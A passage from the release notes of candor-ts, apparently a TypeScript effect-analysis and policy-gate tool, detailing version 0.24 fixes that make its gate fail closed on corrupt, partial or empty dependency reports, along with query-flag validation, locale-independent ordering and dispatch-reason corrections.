the unchained arm does* across entry, coverage, verdict and exit. Strictly additive: only unreadable
values are dropped, every entry that reads cleanly is joined untouched, and a corrupt entry does not
withdraw an intact sibling.

**⚠ ⟨0.24⟩ A PRESENT-BUT-UNPARSEABLE §2 KEY IS CORRUPT INPUT, NOT ITS EMPTY VALUE** (SPEC §2: "a reader
that recovers from a type mismatch by substituting the default … the language's convenience default is the
fail-open direction on every key in this format"). Under ⟨0.21⟩ an entry with no effects is a **positive
purity claim**, so an entry whose `inferred` was coerced from `[1]` to `[]` did not become a gap — it
became a lie, and `gate --report` certified it (measured: exit 0, `{"ok":true,"violations":[]}`). A
21-row matrix over the same policy measured **12 of 14 corrupt-key shapes gating GREEN** before the fix.
`gate --report` (and the MCP `candor_gate` tool) now **exit 2, naming the key**, with no verdict document,
on a §2 key that is *present* and of the wrong shape: entry `fn`/`inferred`/`direct`/`calls`/`unknownWhy`/
`netClass`/`hosts`/`declared`/`undeclared`/`overdeclared`, and envelope `functions`/`analyzed`/`unanalyzed`.
Three shapes worth naming: `unanalyzed: ["src/broken.ts"]` — a bare string list — was dropped and gated
green (the spec records all four engines doing this, and `unanalyzed` non-emptiness *is* the fail-closed
trigger); `analyzed: {count: true}` (swift's NSNumber-bridge case) read as judged-nothing and exited 0; and
`analyzed: {count: 0.5}` / `{count: -1}` rode **verbatim into the verdict document** as a fractional and a
negative analyzed-universe size.

**ABSENT is untouched, and that is half the rule.** An absent key takes its documented default and still
exits 0 — a missing `inferred`, a missing `unanalyzed`, a pre-⟨0.21⟩ report with no `analyzed` at all, an
`analyzed: {}` whose `count` is simply absent, and a present-but-*empty* `unanalyzed`. A wrong-typed key
that **no verdict reads** (`loc`, `hash`, `unresolved`, `unitKind`) is likewise not a refusal: refusing
there would be a spurious-refusal machine rather than a gate. Read-only queries keep the coercion —
`show`/`map`/`tour` over the very bytes the gate refuses still answer, because they return what they found
rather than certifying. Verified on real scan output: hal-explorer (45 entries) and ukri-tfs (4121
entries) gate byte-equal to `scan --policy` across three policies with no spurious refusal.

**⚠ ⟨0.24⟩ A PARTIALLY-CORRUPT MULTI-REPORT PREFIX NO LONGER GATES GREEN** (SPEC §3.1: "a report that
cannot be parsed is corrupt input, not an effect-free package … A located report that yields no
trustworthy functions MUST fail loudly"). `gate --report <prefix>` refused only when EVERY file under the
locator failed to load; with one clean sibling beside one truncated mid-write sibling, the survivor kept
the entry count above zero and the gate exited **0** with `{"ok":true,"violations":[]}` — while the
truncated sibling was the one carrying the `Net` the policy denied. The per-file disclosure was real, but
it went to **stderr**, and a CI wrapper reads the *document*, which was a clean green with no trace that
half the package was missing. Now: any report under the locator that does not load cleanly is **exit 2
with no verdict document at all** — nothing on stdout, nothing written to `--gate-json <file>` — matching
candor-rust and candor-swift on the same fixture. The stderr per-file disclosure is kept. The MCP
`candor_gate` tool had the same hole on the agent channel (a green `{ok: true, violations: []}` result)
and is fixed with it; the read-only tools keep the looser bar deliberately, since a partial answer is a
smaller claim than a green gate. The regression rows assert on the **document**, with controls proving the
same two-sibling prefix still fires a violation and still certifies when both siblings load.

**⚠ ⟨0.24⟩ A CHAINED REPORT WITH `analyzed.count: 0` NO LONGER BUYS COVERAGE — "I judged nothing" must not
read as full coverage** (SPEC §2's three-row table). A report carrying `functions: []` **and**
`analyzed.count: 0` was strictly MORE confident than not chaining the package at all: every call into it
dropped out of `functions`, which under ⟨0.21⟩ is a positive purity claim, with no `invisible`, no
`coverage.uncovered`, no coverage block in `--gate-json` and no line on stderr — while the same scan with
`CANDOR_DEPS` unset disclosed all four. Measured here first, on a two-package fixture (dep `hit()` reads
`/etc/hosts`, app `go()` calls it, `deny Fs`):

    unchained          go -> inferred: [], invisible: ['ratesdep'], coverage.uncovered, κ nudge   exit 0
    trusted            go -> inferred: ['Fs']                                                     exit 1
    count: 0   (pre)   go -> ABSENT FROM `functions`, no coverage, no verdict block, no nudge      exit 0
    count: 0   (post)  go -> identical to the UNCHAINED row, plus a named stderr line              exit 0

**What the fix restores is the DISCLOSURE, not the verdict.** The empty report carries no effects, so this
arm cannot itself trip a gate — it and the unchained arm both exit 0, and the exit-1 flip exists only
against the *trusted* arm. Re-asserting `Fs` here would fabricate an effect the consumer has no evidence
for. The rule lands in `scan.mjs`'s dep loader as a **third conjunct on the covered set**, beside the §2.1
staleness gate and the ⟨0.21⟩ incompleteness one — coverage is the single mechanism that turns a report's
silence into a purity claim, so this is the third answer to "may this silence speak?", and the existing
`invisible` / `coverage.uncovered` / verdict caveat all fall out of it. Not in the gate: a gate reads its
verdict off a coverage decision already made.

**The second row is the control, and it is why this is not a one-liner.** `functions: []` is equally the
shape of an all-pure dependency, whose empty report §2 chaining rule 3 requires a consumer to BELIEVE.
⟨0.21⟩'s `analyzed.count` is the only thing on the wire that separates them, so the predicate is keyed on
that integer and **never** on the emptiness of `functions`: over 1997 JVM dependency jars, 79 emit
`count: 0` (6 granting coverage) against **104 legitimate all-pure reports** — keying on emptiness would
have withdrawn 104 real claims to catch 6. Both directions are mutation-verified. `analyzed` ABSENT is
judged-nothing **iff** there are no entries (row 3 — a pre-⟨0.21⟩ producer that LISTS functions keeps its
standing); `analyzed` present but unreadable fails **closed**. Entries are never touched, so the change is
strictly additive, and a package chained twice — once judged, once not — keeps its coverage.

**The same rule binds every route a report arrives by, not just the chain** (SPEC §3.1 ⟨0.24⟩: "the
obligation is on the reading, not on the route"). `gate --report`, the MCP `candor_gate` tool and the LSP's
live gate all read a report this engine did not produce and are **not** version-checked, so they are where
a foreign count-0 report actually lands: `gate --report` now prints the caveat beside "no violations" (exit
code and verdict document unchanged — byte-equality with `scan --policy` is §3.1's acceptance test, and a
scan that analyzed nothing writes `{ok: true, analyzed: {count: 0}}` and exits 0), `candor_gate` returns an
additive `judgedNothing` + `caveat`, and the LSP logs it once (an empty editor over such a report is not an
all-clear). Blast radius on real code: of 83 packages scanned out of `node_modules`, **0 emit `count: 0`**
— this engine mints a `<module>` unit per file and refuses to write a report at all when a directory has no
TypeScript sources — while **13 (15.7%)** are the legitimate all-pure kind, the same ratio argument from
the other side. Conformance PART 26's CONTROL SEPARATION for ts moves from `INDISTINGUISHABLE` to
**`SEPARATED on 64/80 cells`**, and its `empty_zero` arm from 56 ABSENT cells to **0**.

**⟨0.24⟩ `gate --report <locator> --policy <file>` — THE GATE AS A FUNCTION OF A GIVEN SIGNATURE.** SPEC
§3.1 makes it a MUST and candor-ts did not have it; PART 27's R6 row printed `NOSURF`, and the 0.24
changelog entry in candor-spec had to be publicly corrected to "pinned 2-of-4" because of it. It lands
here as a QUERY verb, inheriting §3.3.1's grammar unchanged — the same locator rules and discovery
fallback, the same `CANDOR_POLICY` fallback, the same exit-2 on an unreadable policy — with **no
positionals**, exit codes exactly `scan --policy`'s (0 / 1 / 2), and `--json` defined as `--gate-json -`
(a scan's `--json <file>` writes the *report*, and there is no report to write here, so the verb's machine
output is the verdict; a second meaning would be the one place a consumer could tell the two routes apart).

Two things it buys. *It is the supply-chain verb*: gating a dependency's published report is the operation
an adopter wants and could not previously express without re-analysing code they do not have. And *it
makes the code-implements-spec direction testable at all*: every other route into the gate recomputes `S`
from source, so a defect in the **gate** and a defect in the **classifier** were indistinguishable from
any test that could be written — which is exactly how this rung's own §6.2 divergence hid.

**THE MUST NOT.** No re-deriving, widening or re-classifying: `S` and `D` come from the report as given,
and an ABSENT entry is absent — the ⟨0.21⟩ purity claim — never back-filled. A new reader
(`query-core.mjs` `loadGateReport`) reads the report file(s) at the locator and nothing else: no
`.callgraph.json`, no `CANDOR_DEPS` / `.candor/config` `deps` chaining, no `.hierarchy.json`, no
`net-partner` re-mapping. It is a SEPARATE reader because `loadReport` returns only the `functions` array
and discards the envelope, while three fields of the verdict (`analyzed.count`, `unanalyzed`, the ⟨0.15⟩
coverage advisory) are envelope facts — read in the SAME pass as the entries, so the two cannot come from
two reads of a file another process may rewrite between them. Proven with an absent entry beside **three
baits at once** — a callgraph sidecar naming it and edging it to an effectful unit, a chained dep report
giving it the effect outright, and a `.candor/config` `deps` key — verdict clean, with a NEGATIVE CONTROL
(the same baits, the effect written INTO the report) that exits 1, and **mutation-verified**: with the
reader patched to adopt the sidecar-named entry, the absent arm goes 0 → 1.

**⚠ `netClass` IS NOW READ VERBATIM ON EVERY REPORT ROUTE**, which changes MCP `candor_gate` and the LSP
diagnostics as well as the new verb. `netClass` records the PRODUCER's `net-partner` judgment and its
masked-surface flag, neither of which rides the wire — so re-deriving the ⟨0.20⟩ destination class from
`hosts` in a consumer answered with THIS machine's evidence about someone else's project, in both
directions at once: a host the producer classified `known-partner` re-read as `unknown-host` (a
**fabricated** `deny Net[unknown-host]` hit) and a masked surface re-read from its one benign visible
literal, losing `unknown-host` (the fail-open mirror, on the filter a hardening team narrows through). An
entry that carries no `netClass` still falls back to the derivation, which is floored at `unknown-host` —
the direction that cannot un-narrow the filter.

**ANSWERABILITY: a rule whose evidence the wire does not carry is REFUSED (exit 2), never evaluated** —
all three measured fail-OPEN if approximated instead. `forbid A -> B` (whole-policy: a report's `calls` is
effect-relevant, so a crossing into a wholly PURE unit is invisible while `forbid` matches on NAME);
`allow <E> …` (whole-policy: the AS-EFF-008 surface-completeness marker does not ride the wire, and
`netClass: unknown-host` is NOT that marker — it also names a merely unrecognised host); and a
class-scoped `deny` whose scoping datum is an ABSENT optional field (per-(rule, function)) — the live one,
where `deny Net[unknown-host]` over a `Net`-bearing entry with no `netClass` matched an empty set and
returned **exit 0** where the bare `deny Net` returns 1.

**The refusal is MINIMAL, not coarse.** The class set only GROWS and `Reject` is upward-closed in it, so
where the classes determinable from the entry ALONE already intersect the filter, the rule FIRES — missing
data could only have added matches. Only an EMPTY determinable set (does not fire, and more evidence still
could) is refused. One consequence worth naming: because this engine CONTRIBUTES `unresolved` at the entry
that owns a reasonless direct `Unknown` (§6.2 requirement 3), it does **not** repeat the over-broad
refusal SPEC §3.1 records against candor-swift — `deny E Unknown[unresolved]` over such an entry FIRES
rather than exiting 2.

**EQUIVALENCE IS THE ACCEPTANCE TEST, AND IT IS BYTE-LEVEL.** For any report a scan produced,
`gate --report <it> --policy P` produces a `--gate-json` document byte-equal to `scan --policy P`'s —
`analyzed.count`, `reasonClass`, `netClass` and the coverage advisory included — with the same exit code.
Measured over **73 rows and three corpora** at landing (a synthetic fixture exercising every effect and
several reason classes, a 1717-function slice of eslint's rules, and an `unanalyzed`/exit-2 fixture); 22
of them ride in `npm test` as the standing gate, with a non-vacuity control (the matrix must contain
violating rows AND verdicts carrying `netClass`/`reasonClass`) and a check that **no refusal fires on a
self-produced report**. Cross-checked against `candor-spec/reference/policy_model.py` over **19 968 rows**
(1536 REACHABLE signatures × 13 verbs) — **0 disagreements**, with a mispaired-verb negative control that
fires 768.

Both routes into the gate land in the same `evaluatePolicy` (SPEC §6.2: "THE GATE AND THE DISCLOSURE MUST
APPLY THE SAME RULE, AND SHOULD SHARE THE SAME CODE"), which is what makes "the same verdict from the same
signature" a property of the code rather than of two consistent authors. Also: `--gate-json` on a
read-only query is now a loud exit 2 naming `gate`, rather than silently inert — the gateless-green shape
where a wrapper names a verdict path, nothing writes it, and the wrapper reads no violations and calls the
build clean.

**⚠ `--class` ACCEPTED A VALUE IT COULD NOT HONOUR, AND ANSWERED A NARROWER QUESTION** — SPEC §6.2 ⟨0.24⟩'s
value grammar (`query-core.mjs`, `query.mjs`). `--class dyanmic` — a typo — exited **0** with an empty
filter: `blindspots` and `unverified` both reported **zero** holes, after a one-line warning on stderr that
no CI log reads. A repeated `--class reflect --class native` silently took the FIRST list (the verbs read
`args.indexOf`), answering with less than either flag asked for. Both are exit-0 documents that look
exactly like a clean report.

`--class <c>[,<c>…]` now takes ONE comma-separated list and is NOT repeatable; every token must be one of
the six classes or the aliases `dynamic` / `*`; anything else is a **usage error, exit 2**, naming the
offending token and listing the accepted set, with **no answer document on stdout**:

```
candor-ts: --class: unknown reason class `dyanmic` (accepted: reflect,dispatch,indirect,native,unresolved,setup; aliases: dynamic,*)
candor-ts: --class is not repeatable — pass ONE comma-separated list (e.g. `--class reflect,native`); a second --class is a usage error, not a union
```

**WHY THIS IS THE OPPOSITE OF THE POLICY SIDE, WHERE AN UNKNOWN CLASS IS DROPPED WITH A WARNING.** A token
dropped from a `deny E Unknown[…]` rule leaves that rule **WIDER** — it still fires, on more — so the
mistake surfaces as a failing gate. A token dropped here leaves the filter **NARROWER**, and on
`unverified` a narrower answer is indistinguishable from a real all-clear: the verb whose entire job is to
name the holes a green `pure`/`deny E` layer passes without proving anything reports fewer of them, the
more the user narrows. That is the same fail-open the transitive-resolution fix below closed, arriving
through the argument parser instead of the match rule. A query flag that cannot be honoured is refused.

One bad token poisons the whole list — `--class reflect,dyanmic` is refused rather than partially honoured
as `{reflect}`, since a partial honour is exactly the silently-smaller answer. Validation sits in
`parseClassFilter` (which now throws `ClassFilterError` instead of warning) and is applied at the single
CLI choke point where `--class` is consumed, so it covers **every** verb that takes the flag: `blindspots
--class`, `blindspots --stats --class` and `unverified --class` — this engine's three readers of the
filter — and any future one, without a second copy of the rule.

**No verdict and no selection changes for well-formed input**, asserted by count and not just by exit
code (`test-unit.mjs` at the function boundary, `test.mjs` CLI-10 end to end): unfiltered / `dynamic` /
`*` / a comma list all select what they selected before, `native` still selects 0 at exit 0, and the
repeat test uses two VALID tokens so the only defect under test is the repetition — the message is
asserted, so it cannot pass because some other arg-parse rule happened to exit 2. `blindspots --class`'s
class-set semantics are untouched (§6.2 req 0); the value grammar is a property of the FLAG and applies
wherever the flag is accepted. Pinned four-way by conformance PART 27 row R5 (`value-grammar`), whose
`engine: "*"` waiver — the suite's only one — this closes.

**§4 ⟨0.24⟩'s FIFTH `unknownWhy` kind, `ambiguous:` — AUDITED, ALREADY CONFORMANT, now controlled**
(`test.mjs`, `test-unit.mjs`, `AGENTS.md`; **no production change, no verdict change**). §4 grew a fifth
kind — the analyser's own *name resolution* was ambiguous (two same-named local definitions), so no owner
type could be formed at all; not a `dispatch:` with a missing body, not a `callback:` (no function value).

§4 ⟨0.24⟩ warns that **an engine holds this vocabulary twice and the halves drift**: a prefix/string
classifier feeding §6.2's class table, and a typed/structural one (enum, union, validator, kind-keyed
`switch`). The reference JVM engine had exactly that split — `ambiguous` → `dispatch` on the string path
and a *null* kind → `unresolved` on the typed path, one token, two answers, one engine, silently.
**candor-ts holds it ONCE.** The audit enumerated every construction site (`scan.mjs` emits `reflect:`,
`callback:`, `dispatch:`, plus the `setup`-class `no-node_modules:`) and every read (`reasonClass` and the
`resolveReasonClasses` fixpoint in `policy.mjs`; `blindspots` / `blindspotsStats` / `parseClassFilter` /
`unverified --class` in `query-core.mjs`; the dependency join and the SETUP diagnostic in `scan.mjs`;
`verify-core.mjs` and `lsp.mjs`, both verbatim). There is no enum, no union type, no kind allowlist and no
validator anywhere — every class decision routes through the one prefix table, which has mapped
`ambiguous` → `dispatch` since the reason-scoped-Unknown rung. The failure mode §4 describes is
structurally unreachable here, so nothing was fixed; what was missing was the evidence.

Two ts-specific answers, both pinned by fixture:

- **candor-ts emits no `ambiguous:`** — TypeScript's module system gives every declaration a resolvable
  home — **but it carries them**. The dependency join copies a chained report's `unknownWhy` VERBATIM into
  the consumer's own report keyed by the calling function, and every query verb reads other engines'
  reports directly (`--report` at a candor-rust prefix, where the kind sits on 8710 of 19607
  `Unknown`-bearing entries). §4: *a consumer may need a kind it never emits.*
- **The `callers --include-unknown` frontier keys off the KIND, not the class** (`w.startsWith("dispatch:")`),
  which is what §4 ⟨0.24⟩ requires: `ambiguous:` projects to class `dispatch` but has NO OWNER, so a
  class-keyed frontier admits entries there is nothing to resolve overrides against. Pinned the way
  candor-rust pinned it — the kind-keyed frontier and the class-keyed `blindspots --class dispatch` run
  over ONE report and must DISAGREE about the `ambiguous:` entry. Measured with the frontier mutated to be
  class-keyed: it admits `m.Ambig.go` with `viaDispatchOn: "two same-named local definitions"`, in both the
  hierarchy and the no-hierarchy arm.

**THE CONTROL**, at three levels, because without it *"added a fifth kind"* and *"stopped checking the kind
set"* are the same diff: a fabricated off-vocabulary kind (`banana:whatever`) must round-trip verbatim and
classify through the CONSERVATIVE catch-all (§2 forward-compatibility) — asserted on `reasonClass`
directly, over `query-core` in-process, and end to end through `blindspots --json` / `--class` /
`callers --include-unknown` on a foreign report, plus through the dependency chain. Every assertion was
**mutation-verified**: dropping `ambiguous` from the table (2 unit + 5 behavioural rows red, frontier rows
correctly unmoved), the blanket catch-all → `dispatch` (both controls red at both levels), a class-keyed
frontier (5 rows red), and a kind allowlist on the chain relay (both relay rows red).

`AGENTS.md` was a second copy after all — not of the executable table, but of the vocabulary — and it had
drifted: it named `call:jwt.sign`, an origin string this engine has not emitted since the
`callback:param#i` form landed, and did not mention `ambiguous:` at all. Rewritten to state the closed
five-kind set, which three of them candor-ts actually produces, and that an unrecognised kind round-trips.
The doc drift gate now covers the kind vocabulary alongside the spec-generation strings.

**§6.2 ⟨0.24⟩ CONTRIBUTES — measured UNREACHABLE here, and now pinned so it stays that way** (`test.mjs`,
no behaviour change). The clause replaces a default keyed on the class set being EMPTY with a
*contribution* at the node, because emptiness is not upward-closed: acquiring a second, classifiable
reason REMOVED the default, so a caller of one reasonless dependency was rejected by
`deny E Unknown[unresolved]` while a caller of that dependency AND a reasoned one — strictly worse-known —
passed. It also says the fix belongs where the `Unknown` is CREATED, so the ill-formed state is never
constructed.

candor-ts is already there, twice over. The emitter writes `unknownWhy: ["unresolved"]` on any DIRECT
`Unknown` it could not name, and the trust-marker self-check refuses to write a report at all if an entry
still carries one (`direct carries Unknown but unknownWhy is empty`, exit 2) — the state is not merely
unwritten, it is **unwritable**. MEASURED before assuming it: the gate's empty-set default was
instrumented and run over five real arms — this engine's own sources, execa, got, and execa chained
against 13 dependency reports once TRUSTED and once STALE — for **0 fires and 0 direct-`Unknown`-without-
a-reason entries over 1872 `Unknown`-bearing functions**. The stale arm is the load-bearing one: a
distrusted producer's reasons are deliberately not copied at the join, which is the route candor-java
found to be its ONLY route to the default. Blast radius of implementing the join-side rule anyway: 0 class
sets changed, 0 verdict flips, trusted or stale. So it is not implemented; the invariant is pinned by test
instead, on the stale-dependency arm, asserting the scan SUCCEEDS (an invariant that fails closed is
satisfied only if a report comes out the other side).

**`unverified --class` FAILED OPEN, AND READ THE DIRECT-ONLY FIELD** — SPEC §6.2 ⟨0.24⟩ (`policy.mjs`,
`query-core.mjs`, `query.mjs`). Two independent faults in one predicate, both in the under-report
direction, and `unverified` is the verb whose entire job is to name the holes a green `pure`/`deny E`
layer is passing without proving anything.

1. It matched against `unknownWhy`, which §4 makes **direct-only by design** — a reason names a site in
   the function's *own* body — so a function whose `Unknown` is purely INHERITED carries no reason of its
   own and matched **no filter at all**. Measured on three real targets: **24%** of `Unknown`-bearing
   entries on this engine's own sources and **57–58%** on execa and got carry no direct reason.
2. An entry it could not classify was DROPPED rather than kept, so a hole was excluded by every filter
   *including one naming its own class*.

THE DIAGNOSTIC, now normative and now a test: `--class dynamic` is an alias for every genuine class, so it
must exclude NOTHING — a filtered count below the unfiltered one IS the defect and the gap is its size.
Measured before → after, unfiltered vs `--class dynamic`:

| target | policy | before | after |
|---|---|---|---|
| candor-ts's own sources | `pure` | 207 → 173 (−16%) | 207 → 207 |
| candor-ts's own sources | `deny Net Fs Exec Db` | 208 → 174 | 208 → 208 |
| execa | `pure` | 268 → 158 (−41%) | 268 → 268 |
| execa | `deny Net Fs Exec Db` | 289 → 166 (−43%) | 289 → 289 |
| got | `pure` | 64 → 21 (−67%) | 64 → 64 |
| got | `deny Net Fs Exec Db` | 74 → 25 (−66%) | 74 → 74 |

All six rows converge exactly. The filter still DISCRIMINATES — it is not "everything matches everything":
on execa chained against 13 stale dependency reports (333 holes) it selects 268 `indirect`, 76
`unresolved` and **0** `native`/`reflect`/`dispatch`.

THE REPAIR IS STRUCTURAL, because the root cause was two implementations of one rule. The GATE was never
party to this: it already resolved the class set transitively over the call graph. The divergence was
entirely consumer-side, in the one query that reads a **report** instead of the scan's in-memory graph,
carrying an open-coded second copy of the classification that nothing compared against the first. The
fixpoint and the match rule are now `resolveReasonClasses` / `reasonClassesMatch` in `policy.mjs`, called
by both, and `--class` resolves its `dynamic` alias from the same `DYNAMIC_CLASSES` list a
`deny E Unknown[dynamic]` rule does. The match FAILS CLOSED: an entry whose class set cannot be resolved
at all is KEPT by every filter.

**`blindspots --class` is deliberately UNCHANGED** — same flag, opposite correct behaviour (§6.2 req 0).
It is the SOURCE view (§3.1) and already excludes a unit whose `Unknown` is purely inherited, so every
entry it filters carries a direct reason by construction; resolving transitively there would pull in
exactly the units the verb exists to exclude. Measured, not assumed: `blindspots --class dynamic` already
excluded nothing on all three targets (237/190/55 sources, unchanged). A shared code path is not a shared
defect.

⚠ **REPORT BYTES DEPENDED ON THE AMBIENT LOCALE** — SPEC §2 ⟨0.24⟩ (`scan.mjs`, `query-core.mjs`). Seven
orderings used `String.prototype.localeCompare`, which with no locale argument consults the runtime's
default locale (in Node, taken from `LC_ALL`/`LANG` when ICU is available). One of them — the κ-coverage
ledger's name tiebreak — orders entries INSIDE the emitted report, so this was not a presentation detail:
every *"a default report is byte-identical"* claim in the spec, and the deterministic effects-fingerprint,
rested on an assumption the engine did not hold to.

MEASURED, not argued: one build, one unchanged tree, two scans differing only in the environment produced
reports with **different md5** — `coverage.uncovered` held `tpad, zpad` under `LC_ALL=C` and `zpad, tpad`
under `LC_ALL=et_EE.UTF-8`, because Estonian collates z between s and t. The keys are npm package names,
i.e. **lowercase ASCII** — the case usually assumed safe, and the one the UTF-16 hazard cannot reach.
`LC_ALL=da_DK.UTF-8` breaks a second ASCII pair (`aardvark` after `z`, aa = å). All seven sites now use the
single exported `byCodePoint` comparator that already backed `viaDispatchOn`; `scan.mjs` imports THAT one
rather than growing a near-copy that could drift back apart on inputs no test uses.

This is a **separate and stricter rule** than the ⟨0.24⟩ collation rule below: collation says *which* of
the well-defined orders, this says the order must not consult the environment at all. `localeCompare`
satisfied neither. Marked ⚠ because a report produced under a non-C locale can change bytes across this
release; under `LC_ALL=C` the order is unchanged (C already agreed with code point on these inputs).

The remaining bare `.sort()` calls are a **different** class and are untouched here: UTF-16 code-unit
order — deterministic and locale-independent, so §2-clean, but not code-point order for supplementary
characters.

⚠ **A DOT-FREE `dispatch:` reason was silently DROPPED from `possibleViaUnknownDispatch`** — SPEC §3.1
⟨0.24⟩ (`query-core.mjs`). §4 reserves a dot-free detail for an unresolved dispatch whose owner type could
not be formed at all (candor-rust emits `dispatch:untyped cross-package receiver`). With no owner and no
member, condition (3) — "is a confirmed reacher an override of `OWNER.M`?" — is UNANSWERABLE, and an
unanswerable condition must not be scored as a failed one. MEASURED before the fix on a report carrying one
dotted and one dot-free source: the frontier held only the dotted entry, in BOTH the hierarchy and the
no-hierarchy arm, and no diagnostic named the dropped one. A consumer reads that omission as "no function
may reach the target through an unresolved dispatch" — the claim the engine is not entitled to make. Such
an entry is now disclosed with `viaDispatchOn` set to the raw detail verbatim, recognised STRUCTURALLY (no
`.`) and short-circuited BEFORE the owner/member split is attempted. Two further shapes were measured here,
both from the split helpers falling back to the WHOLE STRING with no dot — which degrades the override test
into string equality between a reason detail and a function name: a detail equal to a reacher's whole qual
was disclosed, but only by REFLEXIVITY over a string that is not a type name (right output, wrong reason);
and a detail equal to a DOTTED reacher's simple method name was disclosed in the no-hierarchy arm and
DROPPED in the hierarchy arm — the same report answered two ways by whether a sidecar happens to exist.
The frontier over-lists by construction and asserts nothing into `transitive`, so a spurious entry costs
precision while a dropped one is a false all-clear. Controls (a source with no dispatch reason; a dotted
reason that genuinely fails condition (3)) are pinned OUT, so this is a widening and not a blanket.

**`viaDispatchOn` now collates by UNICODE CODE POINT** — SPEC §3.1 ⟨0.24⟩ (`query-core.mjs`). A function
carrying several `dispatch:` reasons gets ONE entry whose `viaDispatchOn` is the sorted, deduplicated,
comma-joined union of the passing members and the raw dot-free details, with the two kinds interleaved.
JavaScript's default `Array.sort` orders by UTF-16 CODE UNIT, which puts a supplementary character —
stored as a surrogate pair — BEFORE everything above the surrogate block, the opposite of code-point
order; that is exactly the comparator the clause forbids, so it is replaced with an explicit code-point
one. Pinned against candor-java's end-to-end CLI literals (`run,untyped cross-package receiver,write` and
the dedup case `run`), reproduced byte-for-byte here through this CLI. UTF-8 byte order names the ORDER,
not the METHOD: the comparator does no encoding, because a lone surrogate has no UTF-8 encoding and
encoding-first makes two distinct details compare EQUAL — cardinality-lossy in candor-java, whose
accumulator is a comparator-backed sorted set. Measured here: that loss does NOT transfer, since this
accumulator dedups by `Set` string identity and orders in a separate `Array.sort` that never drops equal
elements. The encoding is refused anyway, because that safety belongs to the accumulator rather than the
comparator and would evaporate on refactor; the lone-surrogate test is kept as a cardinality regression
guard on that shape, and says so rather than claiming a discrimination it does not have.

**A hierarchy-sidecar key this reader cannot interpret is DROPPED, not coerced** (`query-core.mjs`).
`loadHierarchy`'s `norm` turned a non-array value into `[]` and KEPT the key, putting a phantom type — a
name no code declares — into the hierarchy. That is not inert: `callersFrontier` gates on
`Object.keys(hierarchy).length > 0`, so a single metadata key takes the frontier off its documented
over-listing simple-name fallback and onto the precise subtype test, over a hierarchy that can answer
nothing. Measured on candor-java's first `"@superclass"` encoding (an object among arrays, since
flattened producer-side in candor-java `403f24b`): a flat project whose sidecar was `{}` disclosed
`possibleViaUnknownDispatch: [app.Frontier.go]`; the same project with `{"@superclass":{}}` disclosed
`[]`. The `@` extension namespace (SPEC §2.2) and any non-array value are now both dropped — asymmetric
on purpose, because a phantom key can only NARROW this frontier while an unknown key dropped can only
widen it back to the fallback, and this is a "cannot confirm" disclosure that is allowed to over-list.
Note the array-valued spelling is java's CURRENT one, so a type check alone would not have caught it.
NOT changed, and flagged for a ruling: `hasHier` gates on EMPTINESS, rust's `callers.rs` does the same,
and candor-java's `Query.java` gated on ABSENCE and took the precise path over a present-but-empty map,
which narrows. Three engines, two answers, same input. RULED since, in ts's favour — SPEC §3.1 ⟨0.24⟩ makes
an empty sidecar and an absent one the SAME input (both mean the subtype test is unanswerable, so both
over-list); candor-java measured `{}` collapsing its frontier to `[]` entirely, taking the dotted entries
that were working. No change needed here, and the absent ≡ `{}` ≢ populated triple is now a test.

**`--workspace`'s cache ownership is one derivation, and it is recorded from the WRITE** (`scan.mjs`).
`95d0b8b`'s sweep rule — *a file candor would have OVERWRITTEN on success is the file it removes on
failure* — holds only while the writer's name and the sweeper's candidate name are the same string, and
they were two spellings: the writer took `report.package` on trust, `failedDepName` required a non-empty
STRING. A manifest saying `"name": 123` made them disagree, and the disagreement was the unrecoverable
direction: `name.replace` threw, the `catch` read a scan that **exited 0** as a failure, and the sweep
deleted `<directory-basename>.json` — a name that writer would never have produced — while stderr said
"could not scan utils" about a successful scan and the count line claimed to have chained `123` with no
file on disk. Both sides now use the same total derivation. Separately, `answered`/`ownFiles` moved BELOW
the write: they used to be recorded from the SCAN, so a `writeFileSync` that threw (a read-only cache
dir, a full disk) marked the dep answered, the sweep skipped it, and the PREVIOUS run's report stood in
for one this run never put on disk — `95d0b8b`'s own class through the write door. Inert on real input:
**0 of 28,407 real `package.json` manifests across 61 `node_modules` trees have a non-string `name`**,
so the corpus is the fabrication control and the fixtures are the evidence.

⚠ **`--workspace` now re-derives the fixpoint after sweeping a stale cached dep report** (`scan.mjs`).
`95d0b8b` correctly stopped serving a cached report this run did not write, but it swept AFTER the
fixpoint rounds — and every child in those rounds is spawned with `CANDOR_DEPS` pointing at the same
cache, so a sibling that scanned cleanly had already chained the report being deleted and its own cached
report kept that answer. The file went; the conclusion drawn from it survived one hop away, in whatever
the parent then chained. Reproduced on a two-hop workspace (`libb` imports `liba`; `liba` stops being
scannable): the consumer's `callB` was **ABSENT from `functions`** — a ⟨0.21⟩ positive purity claim about
a call into source candor could not read — where the same source with no cache said
`invisible: ['liba']`. Through the interface-CHA join the identical cause moves a GATE the other way:
`deny Fs` **exit 1 warm / exit 0 cold**, red over a body that is no longer on disk. After a sweep the
fixpoint runs once more against the clean cache and the run says so on stderr; one pass suffices, because
a report file only ever appears from a success. **Gated on something having been swept, so a clean
workspace pays nothing.** Measured on vue-core (`runtime-core` chaining `@vue/reactivity` and
`@vue/shared`, whose own coverage ledger names them at 273 and 119 calls): clean arm **byte-identical**
across the change, app report and both dep reports; with `@vue/shared` made unscannable, **0 effect
gains, 0 losses, Unknown delta 0**, and **+53 `invisible` disclosures and +18 entries recovered in the
carrier's report**, 3 of them reaching the consumer. The post-change warm run is now byte-identical to
the cache-free control, which the pre-change one was not. Same shape and reason as candor-swift
`43a0eaa`.

⚠ **A `dispatch:` reason that can name neither an owner nor a member is a `callback:`** (`scan.mjs`).
SPEC §4 reserves `dispatch:` for an unresolved dispatch with a **resolvable owner type AND member** —
`owner.member` is the vocabulary's one normative detail, what conformance PART 10 compares and what the
⟨0.7⟩ dispatch-frontier resolves against the hierarchy sidecar — and says every owner-less unresolved
invocation is `callback:`. Each emission site was substituting the literal words `type`/`member` for
whichever half it could not name, publishing a `dispatch:` no frontier could resolve and a reason CLASS the
other three engines do not give the same input (rust `callback:unresolved call`, java
`callback:…Function.apply`, swift `callback:fn` — all `indirect`). Instrumented over a 15-repo corpus:
1,234 such emissions, every one from the interface-CHA arm, in two shapes that are both function VALUES —
a named type whose content is a CALL SIGNATURE (`interface UnaryFunction { (x: T): R }` — owner, no
member) and a member of an ANONYMOUS type literal (member, no owner). The nameable half is kept in the
`callback:` detail (`callback:src.a.UnaryFunction`, `callback:run`). **Effect sets and entry counts are
identical** across 14 real targets; 695 functions move to reason class `indirect`, monotonically (0 gain
`dispatch`, 0 lose `indirect`). `deny Unknown` and `deny Unknown[indirect]` are unmoved everywhere, so
